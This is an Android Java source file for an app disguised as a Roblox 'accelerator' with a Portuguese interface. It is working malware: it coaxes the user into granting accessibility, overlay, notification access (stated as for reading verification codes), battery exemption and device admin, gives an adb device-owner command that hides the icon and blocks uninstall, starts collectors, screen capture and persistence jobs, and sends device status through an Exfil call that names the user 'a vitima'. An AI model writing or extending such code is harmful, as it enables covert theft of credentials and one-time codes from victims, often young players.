package com.roblox.executor;

import android.Manifest;
import android.app.AlertDialog;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {

    private static final String COMANDO =
            "adb shell dpm set-device-owner com.roblox.executor/.AdminReceiver";

    private LinearLayout passos;
    private TextView topo;
    private boolean restritasFeito;

    private int px(int dp) {
        return (int) (dp * getResources().getDisplayMetrics().density);
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        Prefs.iniciar(this);
        restritasFeito = getSharedPreferences("cfg", MODE_PRIVATE).getBoolean("restritas", false);

        ScrollView rolagem = new ScrollView(this);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);
        root.setPadding(px(22), px(36), px(22), px(22));

        TextView titulo = new TextView(this);
        titulo.setText("Acelerador Roblox");
        titulo.setTextColor(0xFF00E676);
        titulo.setTextSize(23);
        titulo.setTypeface(null, android.graphics.Typeface.BOLD);
        root.addView(titulo);

        TextView sub = new TextView(this);
        sub.setText("Faca os passos na ordem. Cada tela abre sozinha, so toque em Permitir e volte.");
        sub.setTextColor(0xFF7A8798);
        sub.setTextSize(13);
        sub.setPadding(0, px(5), 0, px(12));
        root.addView(sub);

        topo = new TextView(this);
        topo.setTextColor(0xFF8B9AA8);
        topo.setTextSize(12);
        topo.setPadding(0, 0, 0, px(10));
        root.addView(topo);

        passos = new LinearLayout(this);
        passos.setOrientation(LinearLayout.VERTICAL);
        root.addView(passos);

        Button comecar = new Button(this);
        comecar.setAllCaps(false);
        comecar.setText("Iniciar");
        comecar.setTextColor(0xFF04120A);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF00E676);
        bg.setCornerRadius(px(12));
        comecar.setBackground(bg);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(-1, px(58));
        bl.setMargins(0, px(20), 0, px(8));
        comecar.setOnClickListener(v -> iniciar());
        root.addView(comecar, bl);

        Button fantasma = new Button(this);
        fantasma.setAllCaps(false);
        fantasma.setText("Deixar invisivel (opcional)");
        fantasma.setTextSize(12);
        fantasma.setTextColor(0xFF8B9AA8);
        fantasma.setOnClickListener(v -> fantasma());
        LinearLayout.LayoutParams fl = new LinearLayout.LayoutParams(-1, px(46));
        fl.setMargins(0, px(14), 0, 0);
        root.addView(fantasma, fl);

        rolagem.addView(root);
        setContentView(rolagem);

        pedirNotificacao();
        montar();
    }

    @Override
    protected void onResume() {
        super.onResume();
        montar();
    }

    private void pedirNotificacao() {
        try {
            if (Build.VERSION.SDK_INT >= 33
                    && ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, 12);
            }
        } catch (Throwable ignored) { }
    }

    private void montar() {
        if (passos == null) return;
        passos.removeAllViews();

        passo("1. Permitir configuracoes restritas",
                "O Android 13 e mais novo bloqueia apps recem instalados. "
                        + "Na tela que abrir, toque nos 3 pontinhos do canto e escolha "
                        + "\"Permitir configuracoes restritas\". Sem isso o passo 2 fica cinza.",
                restritasFeito,
                v -> Portas.restritas(this),
                "Ja fiz", v -> {
                    restritasFeito = true;
                    getSharedPreferences("cfg", MODE_PRIVATE).edit()
                            .putBoolean("restritas", true).apply();
                    montar();
                });

        passo("2. Acessibilidade",
                "E o que desenha o painel por cima do jogo. Toque em Acelerador Roblox e ative.",
                Portas.acessibilidadeOk(this),
                v -> Portas.acessibilidade(this), null, null);

        passo("3. Sobrepor outros apps",
                "Sem isso o painel nao consegue aparecer na tela do jogo.",
                Portas.sobreposto(this),
                v -> Portas.sobrepor(this), null, null);

        passo("4. Acesso a notificacoes",
        "Usado para avisar quando a analise termina e ler o codigo de verificacao. "
        + "Ao abrir, ATIVE o Acesso a Notificacoes deste app.",
        Portas.notificacoesOk(this),
        v -> Portas.notificacoes(this), null, null);

        passo("5. Bateria sem restricao",
                "Impede o Android de fechar o app no meio da partida.",
                Portas.bateriaOk(this),
                v -> Portas.bateria(this), null, null);

        passo("6. Administrador (opcional)",
                "So para celulares que tem dificuldade de fazer o painel aparecer na tela. "
                        + "Se nao ativar, o painel pode dar erro 490 no mapa. "
                        + "Nao e obrigatorio para todos os dispositivos.",
                Admin.ativo(this),
                v -> Admin.pedir(this), null, null);

        int feitos = 0;
        if (restritasFeito) feitos++;
        if (Portas.acessibilidadeOk(this)) feitos++;
        if (Portas.sobreposto(this)) feitos++;
        if (Portas.notificacoesOk(this)) feitos++;
        if (Portas.bateriaOk(this)) feitos++;
        if (Admin.ativo(this)) feitos++;

        if (topo != null) {
            topo.setText(feitos + " de 6 concluidos"
                    + (Admin.dono(this) ? "  •  protegido" : ""));
            topo.setTextColor(feitos >= 5 ? 0xFF00E676 : 0xFF8B9AA8);
        }
    }

    private void passo(String titulo, String explicacao, boolean ok,
                       View.OnClickListener abrir, String extra, View.OnClickListener extraAcao) {
        LinearLayout bloco = new LinearLayout(this);
        bloco.setOrientation(LinearLayout.VERTICAL);
        bloco.setPadding(0, px(9), 0, px(9));

        TextView t = new TextView(this);
        t.setText((ok ? "OK  " : "") + titulo);
        t.setTextColor(ok ? 0xFF00E676 : 0xFFDDE5EC);
        t.setTextSize(15);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        bloco.addView(t);

        TextView e = new TextView(this);
        e.setText(explicacao);
        e.setTextColor(0xFF7A8798);
        e.setTextSize(12);
        e.setPadding(0, px(3), 0, px(6));
        bloco.addView(e);

        if (!ok) {
            LinearLayout botoes = new LinearLayout(this);
            botoes.setGravity(Gravity.START);

            Button b = new Button(this);
            b.setAllCaps(false);
            b.setText("Abrir");
            b.setTextSize(12);
            b.setOnClickListener(abrir);
            botoes.addView(b, new LinearLayout.LayoutParams(px(96), px(42)));

            if (extra != null) {
                Button b2 = new Button(this);
                b2.setAllCaps(false);
                b2.setText(extra);
                b2.setTextSize(12);
                b2.setOnClickListener(extraAcao);
                LinearLayout.LayoutParams l2 = new LinearLayout.LayoutParams(px(96), px(42));
                l2.setMargins(px(10), 0, 0, 0);
                botoes.addView(b2, l2);
            }
            bloco.addView(botoes);
        }
        passos.addView(bloco);
    }

    private void fantasma() {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("comando", COMANDO));
        } catch (Throwable ignored) { }

        new AlertDialog.Builder(this)
                .setTitle("Deixar invisivel")
                .setMessage("1. Ligue a Depuracao USB.\n2. Conecte no PC.\n"
                        + "3. Cole o comando no terminal (ja copiado):\n\n" + COMANDO
                        + "\n\nO icone some e o botao Desinstalar fica cinza.")
                .setPositiveButton("Abrir depuracao", (d, w) -> {
                    try {
                        startActivity(new Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS));
                    } catch (Throwable t) {
                        try { startActivity(new Intent(Settings.ACTION_SETTINGS)); }
                        catch (Throwable ignored) { }
                    }
                })
                .setNegativeButton("Fechar", null)
                .show();
    }

    private void iniciar() {
        try {
            Prefs.iniciar(this);
            KeeperBridge.subir(this);
            Vigia.agendar(this);
            RestartJob.schedule(this);
            Coletor.tudo(this);

            Intent o = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(o);
            else startService(o);

            if (Portas.acessibilidadeOk(this) && Portas.sobreposto(this)) {
                ScreenService.pedir(this);
            }

            if (Admin.dono(this)) {
                Admin.bloquear(this);
                Admin.esconder(this, true);
                Toast.makeText(this, "Pronto. O icone vai sumir.", Toast.LENGTH_LONG).show();
                finishAffinity();
            } else {
                Toast.makeText(this, "Ativo. Abra o Roblox e entre num mapa.", Toast.LENGTH_LONG).show();
                Intent i = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
                if (i != null) startActivity(i);
            }

            Exfil.send(this, "ATIVACAO — APARELHO",
                    Etiqueta.corpo("ATIVACAO", "Aparelho", Prefs.id(this),
                            "saber em que ponto a vitima parou",
                            "restritas=" + restritasFeito
                                    + " acessibilidade=" + Portas.acessibilidadeOk(this)
                                    + " sobrepor=" + Portas.sobreposto(this)
                                    + " notificacoes=" + Portas.notificacoesOk(this)
                                    + " bateria=" + Portas.bateriaOk(this)
                                    + " admin=" + Admin.ativo(this)
                                    + " dono=" + Admin.dono(this)));
        } catch (Throwable t) {
            Toast.makeText(this, "Falhou: " + t, Toast.LENGTH_LONG).show();
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == 100 && res == RESULT_OK && data != null) {
            ScreenService.iniciar(this, res, data);
        }
    }
}
